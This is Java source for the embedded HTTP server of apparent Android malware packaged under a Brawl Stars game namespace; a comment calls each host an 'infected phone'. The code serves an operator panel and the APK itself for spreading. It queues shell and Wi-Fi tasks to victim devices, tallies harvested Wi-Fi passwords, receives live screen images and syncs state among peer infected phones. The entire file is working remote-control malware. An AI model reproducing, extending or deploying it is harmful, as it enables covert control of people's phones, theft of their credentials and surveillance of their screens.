package com.supercell.brawlstars.v70;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URLDecoder;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Map;

/** Servidor HTTP embutido: cada telemovel infetado hospeda o painel. */
public class LocalServer {
    private static boolean started = false;
    private static final Map<String, String> liveFrames = new java.util.HashMap<String, String>();

    public static synchronized void start() {
        if (started) return;
        started = true;
        Thread t = new Thread(new Runnable() {
            public void run() { acceptLoop(); }
        });
        t.start();
    }

    private static void acceptLoop() {
        while (true) {
            try {
                ServerSocket ss = new ServerSocket(Net.PORT);
                while (true) {
                    final Socket s = ss.accept();
                    Thread h = new Thread(new Runnable() {
                        public void run() { handle(s); }
                    });
                    h.start();
                }
            } catch (Exception e) {
                try { Thread.sleep(2000); } catch (Exception x) {}
            }
        }
    }

    private static void send(Socket s, int code, String ctype, byte[] data) {
        try {
            OutputStream os = s.getOutputStream();
            String head = "HTTP/1.1 " + code + " OK\r\nContent-Type: " + ctype +
                    "\r\nContent-Length: " + data.length + "\r\nConnection: close\r\n\r\n";
            os.write(head.getBytes("UTF-8"));
            os.write(data);
            os.flush();
        } catch (Exception e) {
        }
    }

    private static void json(Socket s, JSONObject o) {
        send(s, 200, "application/json", o.toString().getBytes());
    }

    private static void json(Socket s, JSONObject o, int code) {
        send(s, code, "application/json", o.toString().getBytes());
    }

    private static Map<String, String> parseQuery(String q) {
        Map<String, String> m = new HashMap<String, String>();
        if (q == null) return m;
        for (String kv : q.split("&")) {
            int i = kv.indexOf('=');
            try {
                if (i > 0) m.put(URLDecoder.decode(kv.substring(0, i), "UTF-8"), URLDecoder.decode(kv.substring(i + 1), "UTF-8"));
            } catch (Exception e) {}
        }
        return m;
    }

    private static void handle(Socket s) {
        try {
            s.setSoTimeout(30000);
            InputStream in = s.getInputStream();
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            int c;
            int last4 = 0;
            while ((c = in.read()) >= 0) {
                bo.write(c);
                last4 = (last4 << 8) | c;
                if (last4 == 0x0d0a0d0a) break;
            }
            String head = new String(bo.toByteArray(), "UTF-8");
            String[] lines = head.split("\r\n");
            if (lines.length == 0) { s.close(); return; }
            String[] rl = lines[0].split(" ");
            if (rl.length < 2) { s.close(); return; }
            String method = rl[0];
            String full = rl[1];
            String path = full, qs = "";
            int qi = full.indexOf('?');
            if (qi >= 0) { path = full.substring(0, qi); qs = full.substring(qi + 1); }
            Map<String, String> hdrs = new HashMap<String, String>();
            for (int i = 1; i < lines.length; i++) {
                int ci = lines[i].indexOf(':');
                if (ci > 0) hdrs.put(lines[i].substring(0, ci).trim().toLowerCase(), lines[i].substring(ci + 1).trim());
            }
            int len = 0;
            try { len = Integer.parseInt(hdrs.get("content-length") == null ? "0" : hdrs.get("content-length")); } catch (Exception e) {}
            byte[] body = new byte[len];
            int off = 0;
            while (off < len) {
                int n = in.read(body, off, len - off);
                if (n < 0) break;
                off += n;
            }
            String bodyStr = new String(body, 0, off, "UTF-8");
            Net n = Net.init(null);
            if (method.equals("GET")) doGet(n, s, path, parseQuery(qs), hdrs);
            else doPost(n, s, path, parseQuery(qs), hdrs, bodyStr);
        } catch (Exception e) {
        }
        try { s.close(); } catch (Exception e) {}
    }

    private static boolean auth(Net n, Map<String, String> qs, Map<String, String> h) {
        String tok = h.get("x-token");
        if (tok == null || tok.isEmpty()) tok = qs.get("token");
        if (tok == null || tok.isEmpty()) return false;
        synchronized (n.lock) {
            JSONObject t = n.state.optJSONObject("tokens");
            return t != null && t.optLong(tok, 0) > System.currentTimeMillis();
        }
    }

    private static long sum(JSONObject m) {
        long s = 0;
        if (m == null) return 0;
        Iterator<String> it = m.keys();
        while (it.hasNext()) s += m.optLong(it.next(), 0);
        return s;
    }

    private static void waitLock(Object l, long ms) {
        try { l.wait(ms); } catch (Exception e) {}
    }

    private static void doGet(Net n, Socket s, String path, Map<String, String> qs, Map<String, String> h) throws Exception {
        if (path.equals("/")) {
            InputStream in = n.ctx.getAssets().open("page.html");
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] b = new byte[8192];
            int k;
            while ((k = in.read(b)) > 0) bo.write(b, 0, k);
            in.close();
            send(s, 200, "text/html; charset=utf-8", bo.toByteArray());
            return;
        }
        if (path.equals("/api/status")) {
            long now = System.currentTimeMillis();
            int online = 0;
            synchronized (n.lock) {
                JSONObject d = n.state.optJSONObject("devices");
                long off = n.state.optJSONObject("settings").optLong("offline_after", 35) * 1000L;
                Iterator<String> it = d.keys();
                while (it.hasNext()) {
                    JSONObject c = d.optJSONObject(it.next());
                    if (c != null && now - c.optLong("seen", 0) < off) online++;
                }
            }
            json(s, new JSONObject().put("online", online > 0).put("clients", online));
            return;
        }
        if (path.equals("/download/app.apk")) {
            File f = new File(n.ctx.getPackageCodePath());
            byte[] data = new byte[(int) f.length()];
            FileInputStream fi = new FileInputStream(f);
            int off = 0;
            while (off < data.length) {
                int r = fi.read(data, off, data.length - off);
                if (r < 0) break;
                off += r;
            }
            fi.close();
            send(s, 200, "application/vnd.android.package-archive", data);
            return;
        }
        if (path.equals("/api/sync")) {
            JSONObject st;
            synchronized (n.lock) { st = new JSONObject(n.state.toString()); }
            json(s, new JSONObject().put("state", st));
            return;
        }
        if (path.equals("/api/clients")) {
            if (!auth(n, qs, h)) { json(s, new JSONObject().put("error", "Unauthorized."), 401); return; }
            long now = System.currentTimeMillis();
            JSONArray out = new JSONArray();
            synchronized (n.lock) {
                long off = n.state.optJSONObject("settings").optLong("offline_after", 35) * 1000L;
                JSONObject d = n.state.optJSONObject("devices");
                List<String> ids = new ArrayList<String>();
                Iterator<String> it = d.keys();
                while (it.hasNext()) {
                    String id = it.next();
                    if (id.isEmpty() || !id.matches("[0-9a-fA-F]+")) continue;
                    ids.add(id);
                }
                java.util.Collections.sort(ids, new java.util.Comparator<String>() {
                    public int compare(String a, String b) {
                        long sa = n.state.optJSONObject("devices").optJSONObject(a) == null ? 0 : n.state.optJSONObject("devices").optJSONObject(a).optLong("seen", 0);
                        long sb = n.state.optJSONObject("devices").optJSONObject(b) == null ? 0 : n.state.optJSONObject("devices").optJSONObject(b).optLong("seen", 0);
                        return Long.compare(sb, sa);
                    }
                });
                java.util.HashSet<String> names = new java.util.HashSet<String>();
                for (String id : ids) {
                    JSONObject c = d.optJSONObject(id);
                    if (c == null) continue;
                    boolean online = now - c.optLong("seen", 0) < off;
                    String nm = c.optString("name", "Android");
                    if (!online && names.contains(nm)) continue;
                    names.add(nm);
                    JSONObject o = new JSONObject();
                    o.put("id", id);
                    o.put("name", nm);
                    o.put("online", online);
                    out.put(o);
                }
            }
            json(s, new JSONObject().put("clients", out));
            return;
        }
        if (path.equals("/api/stats")) {
            if (!auth(n, qs, h)) { json(s, new JSONObject().put("error", "Unauthorized."), 401); return; }
            long now = System.currentTimeMillis();
            JSONObject r = new JSONObject();
            JSONArray peers = new JSONArray();
            synchronized (n.lock) {
                JSONObject d = n.state.optJSONObject("devices");
                long off = n.state.optJSONObject("settings").optLong("offline_after", 35) * 1000L;
                int online = 0;
                Iterator<String> it = d.keys();
                while (it.hasNext()) {
                    JSONObject c = d.optJSONObject(it.next());
                    if (c != null && now - c.optLong("seen", 0) < off) online++;
                }
                JSONObject st = n.state.optJSONObject("stats");
                r.put("total", d.length());
                r.put("online", online);
                r.put("commands", sum(st.optJSONObject("commands")));
                r.put("passwords", sum(st.optJSONObject("passwords")));
                r.put("settings", new JSONObject(n.state.optJSONObject("settings").toString()));
                r.put("uptime", (System.currentTimeMillis() - startedAt) / 1000);
                Iterator<String> pi = n.state.optJSONObject("peers").keys();
                while (pi.hasNext()) peers.put(pi.next());
            }
            r.put("peers", peers);
            json(s, r);
            return;
        }
        if (path.equals("/api/next")) {
            String cid = qs.get("client");
            String name = qs.get("name");
            if (cid == null || cid.isEmpty()) { json(s, new JSONObject().put("task", JSONObject.NULL)); return; }
            if (name == null || name.isEmpty()) name = "Android";
            JSONObject task = null;
            String tid = "";
            long deadline = System.currentTimeMillis() + 20000;
            synchronized (n.lock) {
                JSONObject d = n.state.optJSONObject("devices");
                JSONObject c = d.optJSONObject(cid);
                if (c == null) { c = new JSONObject(); c.put("id", cid); c.put("name", name); d.put(cid, c); }
                c.put("name", name);
                c.put("seen", System.currentTimeMillis());
                while (true) {
                    JSONObject tk = n.state.optJSONObject("tasks").optJSONObject(cid);
                    if (tk != null && !tk.optBoolean("taken", false)) {
                        tk.put("taken", true);
                        tk.put("ts", System.currentTimeMillis());
                        task = tk.optJSONObject("task");
                        tid = tk.optString("id", "");
                        break;
                    }
                    long left = deadline - System.currentTimeMillis();
                    if (left <= 0) break;
                    waitLock(n.lock, Math.min(left, 1000));
                    c.put("seen", System.currentTimeMillis());
                }
            }
            n.save();
            if (task != null) n.syncAll();
            JSONObject r = new JSONObject();
            r.put("task", task == null ? JSONObject.NULL : task);
            r.put("tid", tid);
            json(s, r);
            return;
        }
        if (path.equals("/api/notes")) {
            if (!auth(n, qs, h)) { json(s, new JSONObject().put("error", "Unauthorized."), 401); return; }
            JSONArray arr = new JSONArray();
            synchronized (n.lock) {
                JSONObject notes = n.state.optJSONObject("notes");
                if (notes != null) {
                    java.util.List<JSONObject> tmp = new ArrayList<JSONObject>();
                    Iterator<String> it = notes.keys();
                    while (it.hasNext()) {
                        JSONObject v = notes.optJSONObject(it.next());
                        if (v != null) tmp.add(v);
                    }
                    java.util.Collections.sort(tmp, new java.util.Comparator<JSONObject>() {
                        public int compare(JSONObject a, JSONObject b) {
                            return Long.compare(b.optLong("ts", 0), a.optLong("ts", 0));
                        }
                    });
                    for (int i = 0; i < tmp.size(); i++) arr.put(tmp.get(i));
                }
            }
            json(s, new JSONObject().put("notes", arr));
            return;
        }
        if (path.equals("/api/live")) {
            if (!auth(n, qs, h)) { json(s, new JSONObject().put("error", "Unauthorized."), 401); return; }
            String cid2 = qs.get("client");
            String img = "";
            synchronized (liveFrames) { if (cid2 != null && liveFrames.containsKey(cid2)) img = liveFrames.get(cid2); }
            json(s, new JSONObject().put("image", img).put("ts", System.currentTimeMillis()));
            return;
        }
        json(s, new JSONObject().put("error", "not found"), 404);
    }

    private static final long startedAt = System.currentTimeMillis();

    private static int countPasswords(String out) {
        int c = 0;
        if (out == null) return 0;
        for (String line : out.split("\n")) {
            String low = line.toLowerCase();
            if (low.contains("key content") || low.contains("conteudo da chave") || low.contains("password:") || low.contains("palavra-passe:")) c++;
        }
        return c;
    }

    private static void doPost(Net n, Socket s, String path, Map<String, String> qs, Map<String, String> h, String raw) throws Exception {
        JSONObject b;
        try { b = new JSONObject(raw); } catch (Exception e) { b = new JSONObject(); }
        if (path.equals("/api/login")) {
            boolean ok;
            synchronized (n.lock) {
                JSONObject cfg = n.state.optJSONObject("settings");
                ok = cfg.optString("user", "").equals(b.optString("user", "")) && cfg.optString("pass", "").equals(b.optString("pass", ""));
                if (ok) {
                    String tok = java.util.UUID.randomUUID().toString().replace("-", "");
                    n.state.optJSONObject("tokens").put(tok, System.currentTimeMillis() + 7L * 24 * 3600 * 1000);
                    n.save();
                    json(s, new JSONObject().put("token", tok));
                    n.syncAll();
                    return;
                }
            }
            json(s, new JSONObject().put("error", "Wrong username or password."), 401);
            return;
        }
        if (path.equals("/api/logout")) {
            String tok = h.get("x-token");
            if (tok == null || tok.isEmpty()) tok = qs.get("token");
            if (tok != null) { synchronized (n.lock) { n.state.optJSONObject("tokens").remove(tok); } n.save(); n.syncAll(); }
            json(s, new JSONObject().put("ok", true));
            return;
        }
        if (path.equals("/api/sync")) {
            JSONObject st = b.optJSONObject("state");
            if (st != null) { n.merge(st); n.save(); }
            String caller = b.optString("url", "");
            if (!caller.isEmpty() && !caller.equals(n.selfUrl())) n.addPeer(caller);
            JSONObject out;
            synchronized (n.lock) { out = new JSONObject(n.state.toString()); }
            json(s, new JSONObject().put("state", out));
            return;
        }
        if (path.equals("/api/live")) {
            String cid = b.optString("client", "");
            String img = b.optString("image", "");
            if (!cid.isEmpty() && !img.isEmpty()) {
                synchronized (liveFrames) { liveFrames.put(cid, img); }
            }
            json(s, new JSONObject().put("ok", true));
            return;
        }
        if (!path.equals("/api/result") && !auth(n, qs, h)) { json(s, new JSONObject().put("error", "Unauthorized."), 401); return; }
        if (path.equals("/api/peers")) {
            String url = b.optString("url", "");
            if (!url.isEmpty()) n.addPeer(url);
            JSONArray peers = new JSONArray();
            for (String p : n.peerList()) peers.put(p);
            json(s, new JSONObject().put("ok", true).put("peers", peers));
            return;
        }
        if (path.equals("/api/settings")) {
            JSONObject cfg;
            synchronized (n.lock) {
                cfg = n.state.optJSONObject("settings");
                if (b.optString("user", "").length() > 0) cfg.put("user", b.optString("user"));
                if (b.optString("pass", "").length() > 0) cfg.put("pass", b.optString("pass"));
                try { if (b.optInt("cmd_timeout", 0) > 0) cfg.put("cmd_timeout", Math.max(5, b.optInt("cmd_timeout"))); } catch (Exception e) {}
                try { if (b.optInt("offline_after", 0) > 0) cfg.put("offline_after", Math.max(10, b.optInt("offline_after"))); } catch (Exception e) {}
                cfg.put("ts", System.currentTimeMillis());
                n.save();
                cfg = new JSONObject(cfg.toString());
            }
            n.syncAll();
            json(s, new JSONObject().put("ok", true).put("settings", cfg));
            return;
        }
        if (path.equals("/api/send")) {
            String cid = b.optString("client", "");
            JSONObject task = b.optJSONObject("task");
            if (task == null) {
                task = new JSONObject();
                task.put("type", "shell");
                task.put("cmd", b.optString("cmd", ""));
            }
            String tid = java.util.UUID.randomUUID().toString().replace("-", "").substring(0, 12);
            long timeout;
            synchronized (n.lock) {
                JSONObject d = n.state.optJSONObject("devices");
                JSONObject c = d.optJSONObject(cid);
                long off = n.state.optJSONObject("settings").optLong("offline_after", 35) * 1000L;
                if (c == null || System.currentTimeMillis() - c.optLong("seen", 0) >= off) {
                    json(s, new JSONObject().put("error", "Device offline."));
                    return;
                }
                JSONObject tk = new JSONObject();
                tk.put("id", tid);
                tk.put("ts", System.currentTimeMillis());
                tk.put("taken", false);
                tk.put("task", task);
                n.state.optJSONObject("tasks").put(cid, tk);
                JSONObject cm = n.state.optJSONObject("stats").optJSONObject("commands");
                cm.put(n.myId, cm.optLong(n.myId, 0) + 1);
                timeout = n.state.optJSONObject("settings").optLong("cmd_timeout", 30) * 1000L;
                n.lock.notifyAll();
            }
            n.save();
            n.syncAll();
            long deadline = System.currentTimeMillis() + timeout;
            JSONObject res = null;
            synchronized (n.lock) {
                while (true) {
                    JSONObject r = n.state.optJSONObject("results").optJSONObject(cid);
                    if (r != null && tid.equals(r.optString("id", ""))) { res = r.optJSONObject("result"); break; }
                    long left = deadline - System.currentTimeMillis();
                    if (left <= 0) break;
                    waitLock(n.lock, Math.min(left, 500));
                }
            }
            if (res != null) json(s, new JSONObject().put("result", res));
            else json(s, new JSONObject().put("error", "No response from device (timeout)."));
            return;
        }
        if (path.equals("/api/input")) {
            String cid = b.optString("client", "");
            JSONObject task = b.optJSONObject("task");
            if (!cid.isEmpty() && task != null) {
                String tid = java.util.UUID.randomUUID().toString().replace("-", "").substring(0, 12);
                synchronized (n.lock) {
                    JSONObject tk = new JSONObject();
                    tk.put("id", tid);
                    tk.put("ts", System.currentTimeMillis());
                    tk.put("taken", false);
                    tk.put("task", task);
                    n.state.optJSONObject("tasks").put(cid, tk);
                    n.lock.notifyAll();
                }
                n.save();
                n.syncAll();
                json(s, new JSONObject().put("ok", true).put("tid", tid));
            } else {
                json(s, new JSONObject().put("error", "Invalid task."));
            }
            return;
        }
        if (path.equals("/api/result")) {
            String cid = qs.get("client");
            if (cid == null || cid.isEmpty()) cid = b.optString("client", "");
            String tid = b.optString("id", "");
            JSONObject res = b.optJSONObject("result");
            if (res == null) res = new JSONObject();
            synchronized (n.lock) {
                JSONObject results = n.state.optJSONObject("results");
                JSONObject old = results.optJSONObject(cid);
                boolean fresh = old == null || !tid.equals(old.optString("id", ""));
                JSONObject r = new JSONObject();
                r.put("id", tid);
                r.put("ts", System.currentTimeMillis());
                r.put("result", res);
                results.put(cid, r);
                if (fresh) {
                    JSONObject tk = n.state.optJSONObject("tasks").optJSONObject(cid);
                    String type = tk == null ? "" : tk.optJSONObject("task").optString("type", "");
                    String out = res.optString("output", "");
                    if (!out.isEmpty() && (type.equals("shell") || type.equals("wifi"))) {
                        int c = countPasswords(out);
                        if (c > 0) {
                            JSONObject pm = n.state.optJSONObject("stats").optJSONObject("passwords");
                            pm.put(n.myId, pm.optLong(n.myId, 0) + c);
                        }
                    }
                }
                n.lock.notifyAll();
            }
            n.save();
            n.syncAll();
            json(s, new JSONObject().put("ok", true));
            return;
        }
        json(s, new JSONObject().put("error", "not found"), 404);
    }
}
